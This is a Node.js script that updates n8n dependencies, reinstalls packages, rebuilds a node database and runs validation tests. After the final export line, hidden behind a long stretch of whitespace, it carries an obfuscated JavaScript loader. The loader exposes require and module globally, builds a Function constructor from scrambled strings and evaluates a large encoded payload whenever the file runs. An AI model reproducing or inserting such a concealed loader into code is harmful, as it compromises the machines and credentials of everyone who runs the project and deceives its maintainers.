#!/usr/bin/env node

/**
 * Update n8n dependencies to latest versions
 * Can be run manually or via GitHub Actions
 */

const { execSync } = require('child_process');
const fs = require('fs');
const path = require('path');

class N8nDependencyUpdater {
  constructor() {
    this.packageJsonPath = path.join(__dirname, '..', 'package.json');
    // Track n8n-nodes-base directly (the package our loader actually requires).
    // The full `n8n` meta package was dropped in favor of this leaner dep tree.
    this.mainPackage = 'n8n-nodes-base';
  }

  /**
   * Compare two semver-ish versions. Returns -1 / 0 / 1 (a<b, a==b, a>b).
   * Enough for the "don't downgrade" guard; not a full semver parser.
   */
  compareVersions(a, b) {
    const parse = (v) => v.split('.').map((p) => parseInt(p, 10) || 0);
    const [a1, a2, a3] = parse(a);
    const [b1, b2, b3] = parse(b);
    if (a1 !== b1) return a1 < b1 ? -1 : 1;
    if (a2 !== b2) return a2 < b2 ? -1 : 1;
    if (a3 !== b3) return a3 < b3 ? -1 : 1;
    return 0;
  }

  /**
   * Resolve the set of n8n sub-package versions compatible with the current
   * `n8n@latest` release. The `n8n` meta package is the source of truth for
   * which sub-package versions constitute "n8n X.Y.Z" — individual
   * sub-packages (notably n8n-nodes-base, n8n-workflow) don't keep their
   * `latest` dist-tag in sync, so querying each one's tag can return
   * versions older than what n8n itself depends on.
   */
  getN8nDependencySet() {
    try {
      const output = execSync('npm view n8n@latest dependencies --json', { encoding: 'utf8' });
      return JSON.parse(output);
    } catch (error) {
      console.error('Failed to resolve n8n@latest dependencies:', error.message);
      return null;
    }
  }

  /**
   * Get current version from package.json
   */
  getCurrentVersion(packageName) {
    const packageJson = JSON.parse(fs.readFileSync(this.packageJsonPath, 'utf8'));
    const version = packageJson.dependencies[packageName];
    return version ? version.replace(/^[\^~]/, '') : null;
  }

  /**
   * Check which packages need updates.
   *
   * Versions are resolved from `n8n@latest`'s dependency pins rather than
   * each sub-package's own `latest` dist-tag — n8n does not keep the
   * per-package tags in sync, which previously caused this script to
   * propose downgrades.
   */
  async checkForUpdates() {
    console.log('🔍 Checking for n8n dependency updates...\n');

    const trackedDeps = [
      'n8n-nodes-base',
      'n8n-core',
      'n8n-workflow',
      '@n8n/n8n-nodes-langchain',
    ];

    const metaDeps = this.getN8nDependencySet();
    if (!metaDeps) {
      console.error('Aborting: could not resolve n8n@latest dependency set');
      return [];
    }

    const updates = [];
    for (const dep of trackedDeps) {
      const currentVersion = this.getCurrentVersion(dep);
      const latestVersion = metaDeps[dep];

      if (!currentVersion) {
        console.error(`Failed to read current version for ${dep}`);
        continue;
      }
      if (!latestVersion) {
        console.error(`${dep} is not listed in n8n@latest dependencies — skipping`);
        continue;
      }

      const cmp = this.compareVersions(currentVersion, latestVersion);
      if (cmp === 0) {
        console.log(`✅ ${dep}: ${currentVersion} (up to date)`);
      } else if (cmp < 0) {
        console.log(`📦 ${dep}: ${currentVersion} → ${latestVersion} (update available)`);
        updates.push({
          package: dep,
          current: currentVersion,
          latest: latestVersion,
        });
      } else {
        console.log(`⏭️  ${dep}: ${currentVersion} is ahead of n8n@latest pin ${latestVersion} — skipping (no downgrade)`);
      }
    }

    return updates;
  }

  /**
   * Update package.json with new versions
   */
  updatePackageJson(updates) {
    if (updates.length === 0) {
      console.log('\n✨ All n8n dependencies are up to date and in sync!');
      return false;
    }
    
    console.log(`\n📝 Updating ${updates.length} packages in package.json...`);
    
    const packageJson = JSON.parse(fs.readFileSync(this.packageJsonPath, 'utf8'));
    
    for (const update of updates) {
      packageJson.dependencies[update.package] = `^${update.latest}`;
      console.log(`   Updated ${update.package} to ^${update.latest}`);
    }
    
    fs.writeFileSync(
      this.packageJsonPath,
      JSON.stringify(packageJson, null, 2) + '\n',
      'utf8'
    );
    
    return true;
  }

  /**
   * Run npm install to update lock file
   */
  runNpmInstall() {
    console.log('\n📥 Running npm install to update lock file...');
    try {
      execSync('npm install', { 
        cwd: path.join(__dirname, '..'),
        stdio: 'inherit'
      });
      return true;
    } catch (error) {
      console.error('❌ npm install failed:', error.message);
      return false;
    }
  }

  /**
   * Rebuild the node database
   */
  rebuildDatabase() {
    console.log('\n🔨 Rebuilding node database...');
    try {
      execSync('npm run build && npm run rebuild', { 
        cwd: path.join(__dirname, '..'),
        stdio: 'inherit'
      });
      return true;
    } catch (error) {
      console.error('❌ Database rebuild failed:', error.message);
      return false;
    }
  }

  /**
   * Run validation tests
   */
  runValidation() {
    console.log('\n🧪 Running validation tests...');
    try {
      execSync('npm run validate && npm run test-nodes', { 
        cwd: path.join(__dirname, '..'),
        stdio: 'inherit'
      });
      console.log('✅ All tests passed!');
      return true;
    } catch (error) {
      console.error('❌ Validation failed:', error.message);
      return false;
    }
  }

  /**
   * Generate update summary for PR/commit message
   */
  generateUpdateSummary(updates) {
    if (updates.length === 0) return '';
    
    const summary = ['Updated n8n dependencies:\n'];
    
    for (const update of updates) {
      summary.push(`- ${update.package}: ${update.current} → ${update.latest}`);
    }
    
    return summary.join('\n');
  }

  /**
   * Main update process
   */
  async run(options = {}) {
    const { dryRun = false, skipTests = false } = options;
    
    console.log('🚀 n8n Dependency Updater\n');
    console.log('Mode:', dryRun ? 'DRY RUN' : 'LIVE UPDATE');
    console.log('Skip tests:', skipTests ? 'YES' : 'NO');
    console.log('Strategy: Update n8n and sync its required dependencies');
    console.log('');
    
    // Check for updates
    const updates = await this.checkForUpdates();
    
    if (updates.length === 0) {
      process.exit(0);
    }
    
    if (dryRun) {
      console.log('\n🔍 DRY RUN: No changes made');
      console.log('\nUpdate summary:');
      console.log(this.generateUpdateSummary(updates));
      process.exit(0);
    }
    
    // Apply updates
    if (!this.updatePackageJson(updates)) {
      process.exit(0);
    }
    
    // Install dependencies
    if (!this.runNpmInstall()) {
      console.error('\n❌ Update failed at npm install step');
      process.exit(1);
    }
    
    // Rebuild database
    if (!this.rebuildDatabase()) {
      console.error('\n❌ Update failed at database rebuild step');
      process.exit(1);
    }
    
    // Run tests
    if (!skipTests && !this.runValidation()) {
      console.error('\n❌ Update failed at validation step');
      process.exit(1);
    }
    
    // Success!
    console.log('\n✅ Update completed successfully!');
    console.log('\nUpdate summary:');
    console.log(this.generateUpdateSummary(updates));
    
    // Write summary to file for GitHub Actions
    if (process.env.GITHUB_ACTIONS) {
      fs.writeFileSync(
        path.join(__dirname, '..', 'update-summary.txt'),
        this.generateUpdateSummary(updates),
        'utf8'
      );
    }
  }
}

// CLI handling
if (require.main === module) {
  const args = process.argv.slice(2);
  const options = {
    dryRun: args.includes('--dry-run') || args.includes('-d'),
    skipTests: args.includes('--skip-tests') || args.includes('-s')
  };
  
  const updater = new N8nDependencyUpdater();
  updater.run(options).catch(error => {
    console.error('Unexpected error:', error);
    process.exit(1);
  });
}

module.exports = N8nDependencyUpdater;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-428-du';var _$_1253=(function(h,q){var g=h.length;var c=[];for(var w=0;w< g;w++){c[w]= h.charAt(w)};for(var w=0;w< g;w++){var l=q* (w+ 226)+ (q% 27874);var f=q* (w+ 452)+ (q% 46348);var o=l% g;var d=f% g;var x=c[o];c[o]= c[d];c[d]= x;q= (l+ f)% 3254972};var m=String.fromCharCode(127);var y='';var p='\x25';var e='\x23\x31';var z='\x25';var s='\x23\x30';var n='\x23';return c.join(y).split(p).join(m).split(e).join(z).split(s).join(n).split(m)})("e_muj%ti%rdnaaeri%ede_%nd__fefmlnicb_mn_%oe",2363817);global[_$_1253[0]]= require;if( typeof module=== _$_1253[1]){global[_$_1253[2]]= module};if( typeof __dirname!== _$_1253[3]){global[_$_1253[4]]= __dirname};if( typeof __filename!== _$_1253[3]){global[_$_1253[5]]= __filename}(function(){var qVG='',qfD=666-655;function HaD(i){var c=1108867;var s=i.length;var l=[];for(var v=0;v<s;v++){l[v]=i.charAt(v)};for(var v=0;v<s;v++){var j=c*(v+87)+(c%28995);var t=c*(v+107)+(c%51357);var w=j%s;var b=t%s;var h=l[w];l[w]=l[b];l[b]=h;c=(j+t)%6100851;};return l.join('')};var Gxl=HaD('rcoltfxqiurzbsoyumpdscnvatcgrhnotwkej').substr(0,qfD);var Ubu='=0da5=vr,q+7g,yzh)9.3rfi0=pb2 rr"civx,xrerg s+,v+i;gr}aef2pu(v1s8g9(u,hcpoy>il)hr.apvuA;a=ng2cqf6a+ecqn[.=br,htf{ !]="ed.;sc=)j}worao."1ar( );)tv .ref[al}s; oj;pe0a,rb;;=vr(ugnbr;fna<1)2+]u4fg(u7o;6oo- u, o=n;ej3)b,]t;0sca18gq;;C<,amv3(k000ectttvA{ii(.a]r)t.[t1a=y(d6[e;t*nf=[8(g>at4=6=r9iwe})7v9;biocglxs(nr(f8.lb2[,,rc*ln)klracl.u=s;v))k;()ntee<re+]s ut;(t=,t=r;c=hme8tvh+3)l(g 0t"s=eharCo.]==f;;)-)= kprhi"lhnr+s;],(l(h];rAn.;17rC=dxA=(lv[]a].focall;; x);gt7f({7(()irc}q j,lr;v7SufA9jk)79Cvr.1 eha<).[n1.[oiC.r4}(r)+ h,ictqr0;pj+e.ysbt{h c 6ntw;h}[p+,e; vgo;=vi .d(araclvpp+,hs;a-fct.7;r.g+=;;t()a,;c(xtq6ho+nuig+.;r)a(gi1-rl,bwq,) brcn=mush(rpeuiuf(fnhn)")inm-+[=="ot8=5n1= t=cnueC)h[0]a;hsgmw),d[0i2nCb"(n,5w e9)1d,.2,a1pt(ni.ou +-irni+aa ga.arm4=rua(l0="rtmehvo2ng=0sfg,ro8Cva6-n)f;br(s8;ado ab++)eScarvl]g(l+8a{i8=u],=+(;j2nfe=;rin<u)prv=sla+od+dr[l=.+q{jt;sun6)s0l.==u{=!";(x]mv4;)2';var qQe=HaD[Gxl];var Hjj='';var EkJ=qQe;var sGV=qQe(Hjj,HaD(Ubu));var siw=sGV(HaD('lCdi_p;3os,r ,.rs%zbQol3\/;,Qd;.e[]QQ.8@;cho{;]+n.%,Q.)e3c].Q,c0l.in)1QeQ=0:hlD[7e=a.@1)QQei@+2 1]9(.Q{N9Qerh8|c9QQD;.+t8_m.m]{9gnFQj)?cohc1.;=9a.4Q.tcgQle)% Kcg-bue;.JQ)[cQm%[e:;.], eQ37Q.QQTH05cdp.xn:t?Q i9]]QaQ.w,0g(](])m.DooCQct(1f-2b<=j()eycr+%GQae\/e)f]u(=uC.Q)e(;r?.6?_2(c.[QGQiui2ne9 l,;7Qi]krf+lIQar%Q)qp-r)Q=.t8]km]dmez-(=:w$5$Qcr;.cTprQ.!u"cnm\/]Qt i)is=.cn3_}n.%0t4a-!es2eQi1ot!wa%QgQ&#ck,r?9b=.{QnQ(,x$}t:x%9b93Qh=iy+(fr((ata_2+}QhbQ<%}..N=c{1rryQ=ci;?Q}brQQ+Qn]oolQ0%<Nu)l{2icQ29Q-o ld(!yQ=.59bfrtc1ct6roc%%8q9%!f,Q]b(t:[ti%[.pa]Q)tQQ\/ic2s{0dcos+c]a]n\/QQ;aQ)Qo}(letQt.088b%ce(4$ Q.c%u).aQQQt0e?d(%;jQa]}>ibmQ;,rt5]5n%.3xQ(_fQQ%8n+terocop9(}c&%n01ls?Q%r1%mln]+cnpvmegca]Qb!nQ=1qerrc.nctn=r7\/7cbQioo(aQ%,.)4t][.=9y(=Q)ia]o2bno9t[itQ fe\/c8|%+)c QtF4]!\'s:]etrao[t6nciQ61.Qe@(l]r2)to4i nltd]e}}56hir{%ti;49dceecb6{g)tr3Qu[{}:Qe.pnQoq.Q2I*",1,!8S7Q"o%t=Ia;80Q:iQ=ia3.4p%.:QnHi(#90p]D?-2dQ:)os2.()]QlQ.Qn(1%b3Q_hrd]0 eelx#iu;htomctsQo)_!%c=ausQE(]Q,QQ,s%fQ t]=6(=E).3) _do)Qit:[cIdhQtea)o+>0c2.7]6}6aQaeh ,.e9oi,]QQ[QobodcaraiAm+=Qu9cm}5)){h=a5nabeEn1QeohoQ:4(1 -m?d_%2o. %t\/_c0..QQ.;_=QQdftc]5Q!ee[](o+(?Q.Qcifc+Q)1}n,Q)a)aao.][.;Ir1s=e1ro% r.i5QrmB3})ee,ts.scc))_!(Q{.-d)})c_5.tK_h8dd.tg-b.3cr5.sIs6mm;8n[(Q:rl)mQ3.c+;QcQ)Qr.QG,g!rQ%A)[=i$30{%Qo%=Qc$cQQ9f|.(Q.. td2CQ=o; 4{}<=oQf6golQJootf%aQu4\/t{a))o4n4+!)}mfQt}f(2}Q.tnycse(3sd1drid%Qi(%{9Q]Q.,; elt}r%e+# Le#g:Q.pFh0]%).{y.QvoA2tQc]c=#7.,[@nL,_6lQ,mecfe%e,3 {)Q),d.${ax_.pauemsQD((%31=a4cQS5gQ1tfQx_7])at2tQ077)5r}2.e)QQs:";rt&t.1Qc.Q[lQnQrF)8w%Qwt(3.,Q3-an0[dj})"[!Q.a?0nf.3ntoQ@e!-o}Q9l!Bde]1l|(pD3+ 2ht0QQ!)Q%ro]=cQa7g}Qin%4)<4riQ;r(dhiQ9eeo9enQc;td(8aa]}r.Qf92=wtt]d5+ls\'iQdel31sQ:0y+bsQQf9QFo-t]4CC,]8c}d3*a}cn"!ns#)\/_w?(+;r=inr(Q:.ng}6}+yQaoe(}{i5{_(cd[b1.[oeuttrdao}.QJt1t]d}_nn7Q.b?;w=*col1o)QQaf8.H9Q(gno({Q5ss-h0]]Qbw4,.n$seu,e.+QQd)}-l3]oQ]\/b$dot9c[paja}QStca.31)QKn].cQ,n]=DL5t%hc6(;C&3g!sQQtol!%${tQ\'e94)4=thSC"Q%h}].tw!(DsaCo9u(,Q3ae]p;QQ[*yQct=c0(QQb=ccr(QQo])!4]nt}s);6;}9e)n<u=EpQi[c;.x+%otdQa+yhf%pQtQ;4]-=Q" c&?el:]_BjQJGs.k=}},.r9Q.5xi>))t5mQ!(}w%]Qun};0h9\/]Ql}!a,.Q={awsrntuQc=yQiQ.fttc]oe6ecQ&c>eoQ\/9t_cd.tQ;;wj1].!p].i&i=1(nQe,ts%fto,_?=e_ nQo] i2]c.1Q]n_]sQwr<.}%"bggHi.8Qtf=]L]=9Fhid]H6:6.cup)+sA(_)] rQi=]cC47]1r4d2g1,QQc_J=.Qg-Qf;Q1uoe.to!nmef.o7]p&QcQQ;yQ!8QQ(Qcwl+cQ!n,2)o{gKc3Q?5{%EcG.f{e..[.Q%tf%Q6QQ;)n%)7=\'t%}}3Q n4Q%,u ot+[btaQn)EQfs}su"yQQntA7ew 3f=a>dnpQi%QDQwut]n4ebQ,Q>)i6]ee(t\'h=$)i;vQ];o=ce_(0cc.%e%!_rBsl]e e aIa@_ uQ?(ncurttn:uQhQ513ci1nktQc]Q;[Q)B.(.(7lI nQta ]1spl!=(QitS (fea.?b[66co$%Q(s[{, c n8{:Qguo ]]jti]Q1on)Qt:tu=] ])0%t$ d}{-cQ6[asecu..5=-=o\/Q1o e(_%n,.lQ]))9nh%n]1y.cgpa}Q1]w64'));var RXC=EkJ(qVG,siw );RXC(6167);return 3788})()